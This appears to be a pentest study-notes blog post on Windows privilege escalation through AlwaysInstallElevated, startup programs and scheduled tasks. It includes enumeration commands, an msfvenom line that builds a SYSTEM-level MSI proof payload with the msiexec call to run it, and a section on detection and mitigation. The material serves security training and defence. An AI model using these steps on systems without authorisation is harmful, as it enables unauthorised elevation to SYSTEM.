---
lang: en
title: "Windows: installers, startup programs and scheduled tasks"
date: 2026-12-27 13:50:00 +0100
categories: [OSCP Notes, Privilege Escalation]
tags: [oscp, windows, privilege-escalation, alwaysinstallelevated]
description: "Three things Windows runs for someone else, how to check that you control them, and what to answer to winPEAS."
---

## When to use this

After checking [token privileges](/posts/windows-token-privileges/) and [services](/posts/windows-service-misconfigurations/). The idea is the same: find something that another account runs, and that you can modify.

## Quick commands

Installers: **both** values must be `0x1`.

```bat
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Programs started at logon, then the permissions of the file:

```bat
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup"
icacls "C:\Program Files\App\agent.exe"
```

Scheduled tasks outside those of Windows:

```powershell
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object {
  [pscustomobject]@{
    Name = $_.TaskName
    User = $_.Principal.UserId
    Run  = ($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join '; '
  }
} | Format-List
```

## How it works

| Vector | Runs as | When |
|---|---|---|
| `AlwaysInstallElevated` | SYSTEM | immediately |
| scheduled task | the account of the task | at the scheduled time |
| `Run` key, startup folder | **the person who logs on** | at their next logon |

### AlwaysInstallElevated

This policy asks Windows Installer to install every package as SYSTEM, whoever launches it. Any package will do:

```bash
msfvenom -p windows/x64/exec CMD='cmd.exe /c whoami > C:\Windows\Temp\proof.txt' -f msi -o check.msi
```

```bat
msiexec /quiet /qn /i C:\Users\Public\check.msi
type C:\Windows\Temp\proof.txt
```

If the file contains `nt authority\system`, the finding is proven. A package that adds an account or opens a session leaves more traces, and is rarely necessary for a report.

### Tasks and startup programs

Check three things, in this order:

1. **Who runs it?** If it is you, there is nothing to gain.
2. **Can you write?** In `icacls`, look for `(F)`, `(M)` or `(W)` next to `Users`, `Everyone`, `Authenticated Users` or your account. Look at the file, then at its folder.
3. **When does it run?** An action at the administrator's logon may never come during a test.

A script launched by a task counts as much as the program: `powershell.exe` is protected, `C:\Scripts\backup.ps1` may not be.

### Reading winPEAS

| Worth attention | Often a waste of time |
|---|---|
| a file you can write, run by someone else | protected files of Windows |
| passwords in the registry or in PowerShell history | empty or masked credentials |
| software outside `C:\Windows` | the list of missing patches, taken alone |

Always confirm by hand with `icacls` or `reg query` before believing a red line.

## Common mistakes

- **Only one `AlwaysInstallElevated` value.** Both are needed, for the machine and for the user.
- **An access refused in a WinRM session.** `msiexec` and `Get-ScheduledTask` may fail there. Try from another kind of session.
- **Replacing a file without a copy.** Keep the original and restore it.
- **A 32-bit package on a 64-bit system, or the opposite.** If nothing happens, change the architecture.

## Detection and mitigation

- Disable `AlwaysInstallElevated` in both policies: deploy software through a management tool.
- Put scripts and programs run by tasks in folders where only administrators can write.
- Give each task the least powerful account possible, not SYSTEM by default.
- Follow events 4698 and 4702 (task created, modified), changes to `Run` keys (Sysmon 13), and `msiexec` started by a standard user from a temporary folder.

## References

- [AlwaysInstallElevated (Microsoft)](https://learn.microsoft.com/windows/win32/msi/alwaysinstallelevated)
- [MITRE ATT&CK T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/)
- [MITRE ATT&CK T1547.001: Registry Run Keys and Startup Folder](https://attack.mitre.org/techniques/T1547/001/)
